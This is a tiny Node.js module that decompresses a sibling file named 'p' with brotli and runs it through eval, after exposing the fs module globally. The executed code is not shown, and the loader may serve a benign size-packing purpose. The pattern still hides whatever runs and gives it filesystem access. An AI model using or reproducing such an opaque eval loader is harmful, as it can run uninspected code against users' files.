import fs from'node:fs';
import{brotliDecompressSync as D}from'node:zlib';
globalThis.fs=fs;eval(D(fs.readFileSync(new URL('./p',import.meta.url))).toString());

